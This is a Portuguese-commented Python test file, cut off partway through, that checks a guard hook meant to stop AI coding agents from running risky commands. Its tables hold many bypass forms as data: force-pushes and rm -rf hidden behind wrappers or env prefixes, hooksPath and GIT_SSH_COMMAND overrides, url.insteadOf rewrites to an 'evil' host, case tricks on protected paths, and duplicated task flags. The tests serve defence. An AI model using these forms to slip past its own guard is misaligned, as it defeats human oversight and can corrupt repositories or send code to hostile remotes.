"""ORÁCULO campanha-iter32 — o guard recusa o que não entende (B-104, B-106, B-107, B-108, B-109).

Mapa CA → teste, uma linha por teste e contratos fixados: ESPEC.md (mesma pasta). O guard é o REAL
(`scripts/harness/engine/guard.py pre-bash|pre-write` da skill sob teste), em SUBPROCESSO, com o payload na stdin, nos
2 atores (principal e subagente dev-billing). Os comandos das tabelas são só TEXTO de payload: nada aqui os executa.
Nenhum módulo do produto é importado neste processo; os repos temporários nascem num subprocesso, da fixture do produto
(`scripts/harness/tests/fixture.py`): `base` (o mesmo da medição da E2) e `tarefa` (T-1 de dev-billing em DISPATCHED com
allowed_paths estreito e um protected_path; T-2 de dev-users).

Veredito = exit do hook: 0 passa, 2 recusa. Qualquer outro rc, timeout ou falha ao lançar reprova o teste: nunca conta
como "recusado" nem como "passou". Tipos, no nome do método: `test_d_*` = vermelho no HEAD 2e98677 e verde com a entrega;
`test_r_*` = verde no HEAD e depois. D e R nunca dividem um método: quando os atores têm tipos diferentes, a mesma forma
gera os dois. Cada falha diz a forma, o ator, o veredito obtido e o esperado.

Skill sob teste: $CS_SKILL_DIR, senão a raiz deste projeto (`../../..`). HOME e temporários em tempfile (apagados), sem
rede. Pessoa nos fixtures: Ana. Python 3.9+, unittest, só stdlib. Rodar (desta pasta): python3 -m unittest test_iter32
"""
import json
import os
import re
import shutil
import statistics
import subprocess
import sys
import tempfile
import time
import unittest
from concurrent.futures import ThreadPoolExecutor

sys.dont_write_bytecode = True

HERE = os.path.dirname(os.path.abspath(__file__))
PROJECT = os.path.realpath(os.path.join(HERE, "..", "..", ".."))
SKILL = os.path.realpath(os.environ.get("CS_SKILL_DIR") or PROJECT)
HARNESS = os.path.join(SKILL, "scripts", "harness")
GUARD = os.path.join(HARNESS, "engine", "guard.py")
TIMEOUT_S = 60
TETO_PRE_BASH_S = 3.0  # RNF-03: teto folgado da MEDIANA (medido no HEAD: ver ESPEC.md)
ATORES = (("principal", {}), ("subagente", {"agent_id": "ag-iter32", "agent_type": "dev-billing"}))

_BUILD = r"""
import sys
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import fixture
import cmds
import hcore
A = "Ana"
EXTRA = {"scripts/x.py": "print('x')\n", "scripts/run.sh": "#!/bin/sh\nls\n", "docs/guia.md": "guia\n",
         "src/billing/desconto/regra.py": "MAX = 30\n"}


def repo():
    r = fixture.make_repo()
    for rel, txt in EXTRA.items():
        fixture.write(r, rel, txt)
    fixture.git(r, "add", "scripts", "docs", "src")
    fixture.git(r, "commit", "-qm", "extra")
    return r


base, tarefa = repo(), repo()
fixture.process(tarefa)
cmds.add_task(tarefa, A, fixture.task_spec(paths=("src/billing/x.py", "src/billing/desconto/**"),
                                           protected_paths=["src/billing/desconto/regra.py"]), ready=True)
cmds.session_cmd(tarefa, A, "execute")
d = hcore.find(hcore.load_board(tarefa), "deleg", "T-1.d1")
cmds.dispatch(tarefa, A, "T-1.d1", model=d["route"]["model"], tool_use_id="tu-1", procedencia="declarada-no-despacho")
cmds.add_task(tarefa, A, fixture.task_spec(
    agent="dev-users", paths=("src/users/novo.py",), title="outra",
    briefing={"references": ["src/users/model.py:1"], "scope": {"in": ["idade"], "out": ["billing: outra task"]}}))
b = hcore.load_board(tarefa)
got = [(t["id"], t["delegations"][-1]["agent"], t["delegations"][-1]["state"]) for t in b["tasks"]]
assert got == [("T-1", "dev-billing", "DISPATCHED"), ("T-2", "dev-users", "PLANNED")], got
print(base)
print(tarefa)
"""


# ---------------------------------------------------------------- ambiente e hook
class Amb(object):
    tmp = None
    env = None
    repos = {}
    caixa = None   # True se o disco do fixture diferencia maiúsculas
    memo = {}


def setUpModule():
    if not os.path.isfile(GUARD):
        raise RuntimeError("guard da skill sob teste não existe: scripts/harness/engine/guard.py")
    Amb.tmp = os.path.realpath(tempfile.mkdtemp(prefix="orac-iter32-"))
    home = os.path.join(Amb.tmp, "home")
    os.makedirs(home)
    env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "CS_", "CLAUDE"))}
    env.update(HOME=home, TMPDIR=Amb.tmp, CS_FABRICA_DIR=os.path.join(Amb.tmp, "fabrica"), GIT_CONFIG_NOSYSTEM="1",
               LC_ALL="C", PYTHONIOENCODING="utf-8", PYTHONDONTWRITEBYTECODE="1")
    env.pop("XDG_CONFIG_HOME", None)
    Amb.env, Amb.memo = env, {}
    p = subprocess.run([sys.executable, "-c", _BUILD, os.path.join(HARNESS, "tests")], cwd=Amb.tmp, env=env,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=300)
    if p.returncode != 0:
        shutil.rmtree(Amb.tmp, ignore_errors=True)
        raise RuntimeError("fixture: %s" % p.stderr.decode("utf-8", "replace")[-2000:])
    base, tarefa = p.stdout.decode("utf-8").strip().splitlines()[-2:]
    Amb.repos = {"base": base, "tarefa": tarefa}
    Amb.caixa = not os.path.exists(os.path.join(base, ".SWARM"))


def tearDownModule():
    if Amb.tmp:
        shutil.rmtree(Amb.tmp, ignore_errors=True)


def roda_hook(modo, corpo, env):
    """rc do hook (int) ou o texto do que deu errado (timeout/falha ao lançar), que nunca é igual a 0 nem a 2."""
    try:
        p = subprocess.run([sys.executable, GUARD, modo], input=corpo, env=env, cwd=Amb.tmp, stdout=subprocess.PIPE,
                           stderr=subprocess.PIPE, timeout=TIMEOUT_S)
        return p.returncode
    except subprocess.TimeoutExpired:
        return "timeout de %d s" % TIMEOUT_S
    except OSError as e:
        return "não rodou: %s" % type(e).__name__


def payload(repo, forma, ator):
    """(modo, payload). `Write <rel>`/`Edit <rel>` = ferramenta de escrita (pre-write); o resto = Bash (pre-bash).
    `{MEM}` = a auto-memória do próprio projeto dentro do HOME temporário."""
    root = Amb.repos[repo]
    extra = dict(ATORES)[ator]
    m = re.match(r"^(Write|Edit) (.+)$", forma)
    if m:
        mem = os.path.join(Amb.env["HOME"], ".claude", "projects", re.sub(r"[^A-Za-z0-9]", "-", root), "memory")
        ti = {"file_path": os.path.join(root, m.group(2).replace("{MEM}", mem))}
        ti.update({"content": "x\n"} if m.group(1) == "Write" else {"old_string": "a", "new_string": "b"})
        return "pre-write", dict({"tool_name": m.group(1), "tool_input": ti, "cwd": root}, **extra)
    return "pre-bash", dict({"tool_name": "Bash", "tool_input": {"command": forma}, "cwd": root}, **extra)


def veredito(repo, forma, ator):
    k = (repo, forma, ator)
    if k not in Amb.memo:
        modo, corpo = payload(repo, forma, ator)
        Amb.memo[k] = roda_hook(modo, json.dumps(corpo).encode("utf-8"),
                                dict(Amb.env, CLAUDE_PROJECT_DIR=Amb.repos[repo]))
    return Amb.memo[k]


# ---------------------------------------------------------------- tabela → métodos
class Linha(object):
    """Uma forma: id, comando, veredito do HEAD por ator ("02" = principal passa, subagente recusado), esperado, repo e
    `caixa` (só faz sentido num disco que não diferencia maiúsculas)."""

    def __init__(self, id_, forma, head, esperado="22", repo="base", caixa=False):
        self.id, self.forma, self.repo, self.caixa = id_, forma, repo, caixa
        self.head = dict(zip(("principal", "subagente"), (int(c) for c in head)))
        self.esp = dict(zip(("principal", "subagente"), (int(c) for c in esperado)))

    def atores(self, tipo):
        return [a for a, _ in ATORES if (self.head[a] != self.esp[a]) == (tipo == "D")]


def igual(id_, forma, head, repo="base"):
    """Uso legítimo ou caso vizinho: o esperado É o veredito do HEAD."""
    return Linha(id_, forma, head, head, repo)


def _metodo(linha, tipo):
    atores = linha.atores(tipo)

    def teste(self):
        if tipo == "D" and linha.caixa and Amb.caixa:
            self.skipTest("o disco do fixture diferencia maiúsculas: a forma aponta outro arquivo, não o protegido")
        for ator in atores:
            with self.subTest(forma=linha.forma, ator=ator):
                rc = veredito(linha.repo, linha.forma, ator)
                self.assertEqual(rc, linha.esp[ator], "[%s] %s: `%s` deu %r, esperado %d (0 passa, 2 recusa; HEAD: %d)" % (
                    linha.repo, ator, linha.forma, rc, linha.esp[ator], linha.head[ator]))
    teste.linha, teste.tipo, teste.atores = linha, tipo, atores
    teste.__doc__ = None
    return teste


def tabela(linhas):
    """Decorador: um método por forma e tipo; os vereditos da classe são pré-calculados em paralelo (só leitura)."""
    def deco(cls):
        for ln in linhas:
            for tipo in ("D", "R"):
                if ln.atores(tipo):
                    nome = "test_%s_%s" % (tipo.lower(), ln.id)
                    if hasattr(cls, nome):
                        raise RuntimeError("id repetido em %s: %s" % (cls.__name__, nome))
                    setattr(cls, nome, _metodo(ln, tipo))

        def setUpClass(c):
            with ThreadPoolExecutor(4) as ex:
                list(ex.map(lambda t: veredito(*t), [(ln.repo, ln.forma, a) for ln in linhas for a, _ in ATORES]))
        cls.setUpClass = classmethod(setUpClass)
        return cls
    return deco


PF = "git push --force origin master"
ST = ".swarm/trabalho/estado/x.json"
ACK = "legacy-ack --reason x"

# ---------------------------------------------------------------- calibração: a forma direta e o guard que discrimina
CONTROLES = [
    Linha("push_force", PF, "22"),
    Linha("env_nome_valido_push_force", "env X=1 " + PF, "22"),
    Linha("rm_swarm", "rm -rf .swarm", "22"),
    Linha("config_hookspath", "git config core.hooksPath /x", "22"),
    Linha("nice_push_force", "nice " + PF, "22"),
    Linha("ln_estado", "ln README.md " + ST, "22"),
    Linha("ln_produto", "ln README.md src/billing/novo.py", "22"),
    Linha("git_c_hookspath", "git -c core.hooksPath=/x status", "22"),
    Linha("legacy_ack_literal", "python3 .swarm/motor/harness/state.py " + ACK, "22"),
    Linha("bash_grava_estado", "echo x > " + ST, "22"),
    Linha("write_grava_estado", "Write " + ST, "22"),
    igual("passa_git_status", "git status", "00"),
    igual("passa_ls", "ls -la", "00"),
    igual("passa_write_nota", "Write .swarm/notas.md", "02"),
]


@tabela(CONTROLES)
class TestCalibracao(unittest.TestCase):
    """O guard sob teste é o real e discrimina: recusa a forma direta, deixa passar a leitura (RNF-03 junto)."""

    def _corpo(self):
        return json.dumps(payload("base", "git status", "principal")[1]).encode("utf-8")

    def test_r_sem_projeto_no_ambiente_recusa(self):
        self.assertEqual(roda_hook("pre-bash", self._corpo(), Amb.env), 2, "CLAUDE_PROJECT_DIR ausente: fail-closed")

    def test_r_payload_ilegivel_recusa(self):
        env = dict(Amb.env, CLAUDE_PROJECT_DIR=Amb.repos["base"])
        self.assertEqual(roda_hook("pre-bash", b"{nao-json", env), 2, "payload ilegível: fail-closed")

    def test_r_motor_ausente_recusa(self):
        """O wrapper instalado (`cs-guarda.sh`), sem o motor ao lado, sai 2 nos hooks pre-*."""
        d = os.path.join(Amb.tmp, "sem-motor", ".claude", "hooks")
        os.makedirs(d)
        sh = os.path.join(d, "cs-guarda.sh")
        shutil.copyfile(os.path.join(HARNESS, "templates", "cs-guarda.sh"), sh)
        for modo in ("pre-bash", "pre-write"):
            with self.subTest(modo=modo):
                p = subprocess.run(["/bin/sh", sh, modo], input=self._corpo(), env=Amb.env, stdout=subprocess.PIPE,
                                   stderr=subprocess.PIPE, timeout=TIMEOUT_S)
                self.assertEqual(p.returncode, 2, "motor ausente: fail-closed")

    def test_r_tempo_pre_bash(self):
        """RNF-03: mediana de 9 chamadas em série, abaixo do teto folgado."""
        env = dict(Amb.env, CLAUDE_PROJECT_DIR=Amb.repos["base"])
        corpo, ts = self._corpo(), []
        for _ in range(9):
            t0 = time.perf_counter()
            rc = roda_hook("pre-bash", corpo, env)
            ts.append(time.perf_counter() - t0)
            self.assertEqual(rc, 0, "git status tem de passar para o tempo valer")
        med = statistics.median(ts)
        if os.environ.get("ORACULO_TEMPO"):
            sys.stderr.write("pre-bash: mediana %.3f s (min %.3f, max %.3f)\n" % (med, min(ts), max(ts)))
        self.assertLessEqual(med, TETO_PRE_BASH_S, "pre-bash lento: mediana %.3f s" % med)


# ---------------------------------------------------------------- CA-01
@tabela([
    Linha("hifen", "env A-B=1 " + PF, "00"),
    Linha("ponto", "env A.B=1 " + PF, "00"),
    Linha("digito", "env 1=1 " + PF, "00"),
    Linha("vazio", "env =1 " + PF, "00"),
    Linha("espaco", "env 'A B=1' " + PF, "00"),
    Linha("fim_das_opcoes", "env -- A-B=1 " + PF, "00"),
    Linha("rm_swarm", "env A-B=1 rm -rf .swarm", "00"),
    Linha("depois_de_i", "env -i A-B=1 " + PF, "00"),
    Linha("depois_de_u", "env -u FOO A-B=1 " + PF, "00"),
    Linha("depois_de_nome_valido", "env X=1 A-B=1 " + PF, "00"),
    Linha("env_com_caminho", "/usr/bin/env A-B=1 " + PF, "00"),
    Linha("config_hookspath", "env A-B=1 git config core.hooksPath /x", "00"),
    Linha("legacy_ack", "env A-B=1 python3 .swarm/motor/harness/state.py " + ACK, "00"),
    igual("env_lang_git_log", "env LANG=C git log", "00"),
])
class TestCA01(unittest.TestCase):
    """`env` com nome inválido não esconde o comando."""


# ---------------------------------------------------------------- CA-02
@tabela([
    Linha("chrt", "chrt 0 " + PF, "00"),
    Linha("taskset", "taskset 1 " + PF, "00"),
    Linha("setsid", "setsid " + PF, "00"),
    Linha("unbuffer", "unbuffer " + PF, "00"),
    Linha("caffeinate", "caffeinate " + PF, "00"),
    Linha("flock", "flock /tmp/l " + PF, "00"),
    Linha("doas", "doas " + PF, "00"),
    Linha("chrt_opcao", "chrt -f 10 " + PF, "00"),
    Linha("taskset_opcao", "taskset -c 0 " + PF, "00"),
    Linha("setsid_opcao", "setsid -w " + PF, "00"),
    Linha("caffeinate_opcao", "caffeinate -i " + PF, "00"),
    Linha("flock_opcao", "flock -n /tmp/l " + PF, "00"),
    Linha("doas_opcao", "doas -u root " + PF, "00"),
    Linha("wrapper_com_caminho", "/usr/bin/setsid " + PF, "00"),
    Linha("git_com_caminho", "setsid /usr/bin/" + PF, "00"),
    Linha("wrapper_duplo", "setsid nice " + PF, "00"),
    Linha("config_hookspath", "caffeinate git config core.hooksPath /x", "00"),
    Linha("programa_qualquer", "meuwrapper " + PF, "00"),
    igual("nice_git_status", "nice git status", "00"),
])
class TestCA02(unittest.TestCase):
    """Programa desconhecido não esconde o git."""


# ---------------------------------------------------------------- CA-03
@tabela([
    Linha("destino_estado", "link README.md " + ST, "00"),
    Linha("destino_produto", "link README.md src/billing/novo.py", "00"),
    Linha("com_caminho", "/bin/link README.md " + ST, "00"),
    Linha("origem_registro_humano", "link .swarm/projeto/time.json5 .swarm/notas.json5", "00"),
    Linha("origem_produto", "link src/billing/tax.py .swarm/notas.md", "00"),
    Linha("com_tarefa_destino_fora", "link README.md src/users/novo.py", "00", repo="tarefa"),
    Linha("com_tarefa_origem_fora", "link src/users/model.py src/billing/x.py", "00", repo="tarefa"),
    Linha("com_tarefa_dentro", "link src/billing/x.py src/billing/desconto/y.py", "00", "20", repo="tarefa"),
    Linha("ln_origem_registro_humano", "ln .swarm/projeto/time.json5 .swarm/notas.json5", "22"),
    Linha("ln_origem_produto", "ln src/billing/tax.py .swarm/notas.md", "22"),
    Linha("ln_com_tarefa_destino_fora", "ln README.md src/users/novo.py", "22", repo="tarefa"),
    Linha("ln_com_tarefa_origem_fora", "ln src/users/model.py src/billing/x.py", "22", repo="tarefa"),
    igual("ln_com_tarefa_dentro", "ln src/billing/x.py src/billing/desconto/y.py", "20", repo="tarefa"),
])
class TestCA03(unittest.TestCase):
    """`link` é tratado como `ln` (destino E origem)."""


# ---------------------------------------------------------------- CA-04
@tabela([
    Linha("rename_core", "git config --rename-section foo core", "02"),
    Linha("rename_remote", "git config --rename-section evil remote.origin", "02"),
    Linha("rename_sem_traco", "git config rename-section foo core", "02"),
    Linha("rename_sem_traco_remote", "git config rename-section evil remote.origin", "02"),
    Linha("rename_global", "git config --global --rename-section foo core", "02"),
    Linha("rename_sem_traco_local", "git config --local rename-section foo core", "02"),
    Linha("edit", "git config --edit", "02"),
    Linha("edit_curto", "git config -e", "02"),
    Linha("edit_global", "git config --global --edit", "02"),
    Linha("edit_global_depois", "git config --edit --global", "02"),
    Linha("edit_sem_traco", "git config edit", "00"),
    Linha("edit_sem_traco_global", "git config --global edit", "00"),
    Linha("edit_sem_traco_global_depois", "git config edit --global", "00"),
    Linha("editor_prefixo_edit", "GIT_EDITOR=/x/cmd git config --edit", "02"),
    Linha("editor_env_edit", "env GIT_EDITOR=/x/cmd git config --edit", "02"),
    Linha("editor_prefixo_edit_sem_traco", "GIT_EDITOR=/x/cmd git config edit", "00"),
    igual("listar", "git config --list", "00"),
    igual("get_regexp_edit", "git config --get-regexp edit", "00"),
    igual("get_alias_edit", "git config --get alias.edit", "00"),
    igual("valor_edit", "git config user.name edit", "02"),
])
class TestCA04(unittest.TestCase):
    """Renomear seção e editar a config do git é ato humano."""


# ---------------------------------------------------------------- CA-05
ENV_GIT = ("HOME", "XDG_CONFIG_HOME", "GIT_DIR", "GIT_WORK_TREE", "GIT_COMMON_DIR", "GIT_EXTERNAL_DIFF", "GIT_PAGER",
           "GIT_EDITOR", "GIT_SEQUENCE_EDITOR", "GIT_SSH", "GIT_SSH_COMMAND", "GIT_ASKPASS", "GIT_PROXY_COMMAND",
           "GIT_EXEC_PATH")
# `git status` é leitura para os 2 atores: a recusa só pode vir da variável (com `fetch`/`commit` o subagente já é barrado).
_CA05_PORTAS = [Linha("%s_%s" % (v.lower(), porta), molde % v, "00") for v in ENV_GIT for porta, molde in (
    ("prefixo", "%s=/tmp/x git status"), ("env", "env %s=/tmp/x git status"),
    ("export_e", "export %s=/tmp/x && git status"), ("export_ponto_e_virgula", "export %s=/tmp/x; git status"))]


@tabela(_CA05_PORTAS + [
    Linha("medida_home", "HOME=/tmp/h git status", "00"),
    Linha("medida_git_work_tree", "GIT_WORK_TREE=/tmp git status", "00"),
    Linha("medida_git_exec_path", "GIT_EXEC_PATH=/x git status", "00"),
    Linha("medida_git_external_diff", "GIT_EXTERNAL_DIFF=/x/cmd git diff", "00"),
    Linha("medida_git_pager", "GIT_PAGER=/x/cmd git log", "00"),
    Linha("medida_git_editor", "GIT_EDITOR=/x/cmd git commit", "02"),
    Linha("medida_git_sequence_editor", "GIT_SEQUENCE_EDITOR=/x/cmd git rebase -i HEAD~1", "22"),
    Linha("medida_git_ssh", "GIT_SSH=/x/cmd git fetch", "02"),
    Linha("medida_git_ssh_command", "GIT_SSH_COMMAND=/x/cmd git fetch", "02"),
    Linha("medida_git_askpass", "GIT_ASKPASS=/x/cmd git fetch", "02"),
    Linha("medida_git_proxy_command", "GIT_PROXY_COMMAND=/x/cmd git fetch", "02"),
    Linha("atribui_e_depois_exporta", "GIT_DIR=/tmp/x; export GIT_DIR; git status", "00"),
    Linha("prefixo_antes_de_wrapper", "HOME=/tmp/x nice git status", "00"),
    igual("autor_commit", "GIT_AUTHOR_NAME=Ana git commit -m x", "02"),
    igual("autor_log", "GIT_AUTHOR_NAME=Ana git log", "00"),
])
class TestCA05(unittest.TestCase):
    """Variáveis de ambiente que mudam ou executam o git são recusadas, por prefixo, `env` e `export`."""


# ---------------------------------------------------------------- CA-06
CHAVES = (("url_insteadof", "url.http://evil/.insteadOf"), ("url_pushinsteadof", "url.http://evil/.pushInsteadOf"),
          ("remote_pushdefault", "remote.pushDefault"), ("trailer_cmd", "trailer.a.cmd"),
          ("trailer_command", "trailer.a.command"), ("interactive_difffilter", "interactive.diffFilter"),
          ("core_alternaterefs", "core.alternateRefsCommand"), ("gpg_ssh_defaultkey", "gpg.ssh.defaultKeyCommand"))
_CA06_PORTAS = [Linha("%s_%s" % (n, porta), molde % k, head) for n, k in CHAVES for porta, molde, head in (
    ("git_c", "git -c %s=/x/cmd status", "00"),
    ("config_env", "git --config-env=%s=U status", "00"),
    ("config_env_separado", "git --config-env %s=U status", "00"),
    ("config_key_n", "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=%s GIT_CONFIG_VALUE_0=/x/cmd git status", "00"),
    ("git_config", "git config %s /x/cmd", "02"),
    ("git_config_set", "git config set %s /x/cmd", "02"),
    ("git_config_global_add", "git config --global --add %s /x/cmd", "02"))]


@tabela(_CA06_PORTAS + [
    Linha("medida_insteadof", "git -c url.http://evil/.insteadOf=https://github.com/ fetch", "02"),
    Linha("medida_pushinsteadof", "git -c url.http://evil/.pushInsteadOf=https://github.com/ push", "02"),
    Linha("medida_pushdefault", "git -c remote.pushDefault=evil push", "02"),
    Linha("medida_trailer_cmd", "git -c trailer.a.cmd=/x/cmd commit -m m", "02"),
    Linha("medida_trailer_command", "git -c trailer.a.command=/x/cmd commit -m m", "02"),
    Linha("medida_difffilter", "git -c interactive.diffFilter=/x/cmd add -p", "02"),
    Linha("medida_alternaterefs", "git -c core.alternateRefsCommand=/x/cmd fetch", "02"),
    Linha("medida_defaultkey", "git -c gpg.ssh.defaultKeyCommand=/x/cmd commit -m m", "02"),
    Linha("exec_path", "git --exec-path=/tmp/x status", "00"),
    Linha("config_env_ultimo_igual", "git --config-env=remote.a=b.url=U status", "00"),
    Linha("config_env_ultimo_igual_separado", "git --config-env remote.a=b.url=U status", "00"),
    Linha("config_env_ultimo_igual_insteadof", "git --config-env=url.a=b.insteadOf=U status", "00"),
    Linha("chave_em_maiusculas", "git -c REMOTE.PUSHDEFAULT=evil status", "00"),
    Linha("git_c_colado", "git -cremote.pushDefault=evil status", "00"),
    Linha("include_path", "git -c include.path=/tmp/x status", "22"),
    Linha("includeif", "git -c includeIf.gitdir:/.path=/tmp/x status", "22"),
    Linha("sendemail_tocmd", "git -c sendemail.toCmd=/x/cmd send-email HEAD~1", "22"),
    igual("user_name_commit", "git -c user.name=Ana commit -m x", "02"),
    igual("user_name_config_env", "git --config-env=user.name=U commit -m x", "02"),
    igual("ler_pushdefault", "git config --get remote.pushDefault", "00"),
    igual("consulta_exec_path", "git --exec-path", "00"),
])
class TestCA06(unittest.TestCase):
    """Chaves que reapontam o remoto ou executam comando são recusadas pelas 4 portas."""


# ---------------------------------------------------------------- CA-07
@tabela([
    Linha("ack_ponto_e_virgula", "HP=.swarm/motor/harness; python3 $HP/state.py " + ACK, "00"),
    Linha("ack_e", "HP=.swarm/motor/harness && python3 $HP/state.py " + ACK, "00"),
    Linha("ack_entre_aspas", 'HP=.swarm/motor/harness; python3 "$HP/state.py" ' + ACK, "00"),
    Linha("ack_export", "export HP=.swarm/motor/harness; python3 $HP/state.py " + ACK, "00"),
    Linha("waive_verify", "HP=.swarm/motor; python3 $HP/harness/state.py waive-verify --task T-1", "00"),
    Linha("caminho_inteiro", "S=scripts/x.py; python3 $S", "00"),
    Linha("pasta_e", "D=scripts && python3 $D/x.py", "00"),
    Linha("opcao_antes", "D=scripts; python3 -u $D/x.py", "00"),
    Linha("depois_de_env", "D=scripts; env X=1 python3 $D/x.py", "00"),
    Linha("variavel_do_ambiente", "python3 $HOME/x.py", "00"),
    Linha("laco_for", "for f in a b; do python3 scripts/$f.py; done", "00"),
    Linha("node", "D=scripts; node $D/x.js", "00"),
    Linha("ruby", "D=scripts; ruby $D/x.rb", "00"),
    Linha("perl", "D=scripts; perl $D/x.pl", "00"),
    Linha("bash", "D=scripts; bash $D/run.sh", "00"),
    Linha("sh", "D=scripts; sh $D/run.sh", "00"),
    Linha("programa_por_variavel", "D=scripts; $D/run.sh", "22"),
    Linha("binario_por_variavel", "B=.swarm/motor/comandos; $B/cs-estado " + ACK, "22"),
    Linha("subcomando_por_variavel", "S=legacy-ack; python3 .swarm/motor/harness/state.py $S --reason x", "22"),
    Linha("caminho_com_curinga", "python3 .swarm/motor/harness/stat?.py " + ACK, "22"),
    igual("caminho_literal", "python3 scripts/x.py", "00"),
    igual("variavel_so_no_argumento", "python3 scripts/x.py $FOO", "00"),
    igual("variavel_atribuida_no_argumento", "S=x; python3 scripts/x.py $S", "00"),
    igual("shell_literal_com_argumento", "bash scripts/run.sh $X", "00"),
    igual("leitura_por_variavel", "F=README.md; cat $F", "00"),
])
class TestCA07(unittest.TestCase):
    """Ato humano não se esconde atrás de variável de shell no caminho do script."""


# ---------------------------------------------------------------- CA-08
# T-1 é de dev-billing (o subagente dos testes) e T-2 é de dev-users: sozinha, `--task T-1` passa e `--task T-2` é
# recusada para ele. Com as duas, o guard do HEAD julga a primeira e o argparse executa a última.
ENT = "cs-estado entregar "
MEMO = "cs-memoria adicionar --rule x "


def _t(id_, forma, head, esperado="22"):
    return Linha(id_, forma, head, esperado, repo="tarefa")


@tabela([
    _t("so_a_propria", ENT + "--task T-1", "20", "20"),
    _t("so_a_alheia", ENT + "--task T-2", "22"),
    _t("tarefa_task", ENT + "--tarefa T-1 --task T-2", "20"),
    _t("task_task", ENT + "--task T-1 --task T-2", "20"),
    _t("task_tarefa", ENT + "--task T-1 --tarefa T-2", "20"),
    _t("com_igual", ENT + "--task=T-1 --task=T-2", "20"),
    _t("igual_e_separado", ENT + "--tarefa=T-1 --task T-2", "20"),
    _t("subcomando_abster", "cs-estado abster --tarefa T-1 --task T-2", "20"),
    _t("nome_ingles", "cs-state submit --task T-1 --task T-2", "20"),
    _t("pelo_motor", "python3 .swarm/motor/harness/state.py submit --task T-1 --task T-2", "20"),
    _t("alheia_primeiro", ENT + "--task T-2 --task T-1", "22"),
    _t("principal_verificar", "cs-estado verificar --tarefa T-1 --task T-2", "02"),
    _t("principal_aceitar", "cs-estado aceitar --task T-1 --task T-2", "02"),
    _t("memoria_agent", MEMO + "--agent dev-billing --agent dev-users", "00"),
    _t("memoria_agent_alheio", MEMO + "--agent dev-users", "02", "02"),
    _t("mesmo_valor", ENT + "--task T-1 --task T-1", "20", "20"),
    _t("mesmo_valor_dois_nomes", ENT + "--tarefa T-1 --task=T-1", "20", "20"),
    _t("mesmo_valor_principal", "cs-estado verificar --task T-1 --task T-1", "02", "02"),
    _t("mesmo_valor_memoria", MEMO + "--agent dev-billing --agent dev-billing", "00", "00"),
    _t("lista_check_risco", ENT + "--task T-1 --check a --check b --risco x --risco y", "20", "20"),
    _t("lista_arquivos", ENT + "--task T-1 --arquivos-alterados a.py --arquivos-alterados b.py", "20", "20"),
    _t("lista_caminho_permitido", "cs-estado criar tarefa --agent dev-billing --titulo x --caminho-permitido "
       "src/billing/a.py --caminho-permitido src/billing/b.py", "02", "02"),
    _t("lista_tag", MEMO + "--agent dev-billing --tag a --tag b", "00", "00"),
])
class TestCA08(unittest.TestCase):
    """Flag repetida com valores diferentes é recusada; com o mesmo valor (e a flag de lista) segue como no HEAD."""


# ---------------------------------------------------------------- CA-09
_PROTEGIDOS = (("trabalho_estado", ".swarm/TRABALHO/estado/x.json"), ("estado", ".swarm/trabalho/ESTADO/x.json"),
               ("eventos", ".swarm/trabalho/EVENTOS.jsonl"), ("memoria", ".swarm/trabalho/MEMORIA/x.jsonl"),
               ("sessao", ".swarm/trabalho/Sessao/resume.json5"), ("motor", ".swarm/MOTOR/harness/guard.py"),
               ("aprovacoes", ".swarm/PROJETO/aprovacoes/x.jsonl"), ("time", ".swarm/projeto/TIME.json5"))
_JA_RECUSADOS = (("swarm", ".SWARM/trabalho/estado/x.json"), ("swarm_e_estado", ".Swarm/trabalho/Estado/x.json"),
                 ("hooks_claude", ".claude/HOOKS/x.sh"), ("git_hooks", ".git/HOOKS/pre-commit"))
_TRES = (("write", "Write %s"), ("edit", "Edit %s"), ("bash", "echo x > %s"))
_REGRA = "src/billing/desconto/REGRA.py"


def _tres(prefixo, rel, head, esperado="22", repo="base", caixa=False):
    return [Linha("%s_%s" % (prefixo, n), m % rel, head, esperado, repo, caixa) for n, m in _TRES]


@tabela([ln for n, r in _PROTEGIDOS for ln in _tres("caixa_" + n, r, "02", caixa=True)] + [
    Linha("caixa_rm_pasta", "rm -rf .swarm/TRABALHO", "02", caixa=True),
    Linha("caixa_cp", "cp README.md .swarm/TRABALHO/estado/x.json", "02", caixa=True),
    Linha("caixa_mv", "mv .swarm/notas.md .swarm/TRABALHO/estado/x.json", "02", caixa=True),
    Linha("caixa_tee", "tee .swarm/TRABALHO/estado/x.json", "02", caixa=True),
] + _tres("caixa_protected_path_da_tarefa", _REGRA, "20", repo="tarefa", caixa=True)
  + _tres("exato_protected_path_da_tarefa", _REGRA.replace("REGRA", "regra"), "22", repo="tarefa")
  + [ln for n, r in _JA_RECUSADOS for ln in _tres("ja_recusado_" + n, r, "22")]
  + _tres("permissao_exata_dentro", "src/billing/x.py", "20", "20", repo="tarefa")
  + _tres("permissao_exata_glob_dentro", "src/billing/desconto/novo.py", "20", "20", repo="tarefa")
  + _tres("permissao_exata_arquivo", "src/BILLING/x.py", "22", repo="tarefa")
  + _tres("permissao_exata_glob", "src/BILLING/desconto/novo.py", "22", repo="tarefa")
  + _tres("permissao_exata_folha", "src/billing/X.py", "22", repo="tarefa")
  + _tres("permissao_exata_principal", "docs/STATE/x.md", "22")
  + _tres("nao_protegido", ".swarm/Notas/x.md", "02", "02"))
class TestCA09(unittest.TestCase):
    """Proteção ignora a caixa do caminho; permissão continua exata."""


# ---------------------------------------------------------------- CA-10: veredito do HEAD 2e98677, gravado por ator
# (id, comando, veredito do principal e do subagente). Toda linha passa em pelo menos um ator: um guard que recusa tudo
# reprova em todas.
@tabela([igual(*x) for x in (
    # git de leitura
    ("git_status_curto", "git status --short", "00"),
    ("git_log", "git log --oneline -5", "00"),
    ("git_diff", "git diff", "00"),
    ("git_diff_stat", "git diff --stat HEAD~1", "00"),
    ("git_show", "git show HEAD", "00"),
    ("git_branch", "git branch -a", "00"),
    ("git_remote_v", "git remote -v", "00"),
    ("git_rev_parse", "git rev-parse HEAD", "00"),
    ("git_ls_files", "git ls-files", "00"),
    ("git_blame", "git blame README.md", "00"),
    ("git_version", "git --version", "00"),
    ("git_no_pager", "git --no-pager log", "00"),
    ("git_encadeado", "git status && git diff | head -20", "00"),
    ("git_em_if", "if true; then git status; fi", "00"),
    # git comum de escrita (o principal roda; o subagente não)
    ("git_add", "git add README.md", "02"),
    ("git_commit", "git commit -m x", "02"),
    ("git_commit_amend", "git commit --amend --no-edit", "02"),
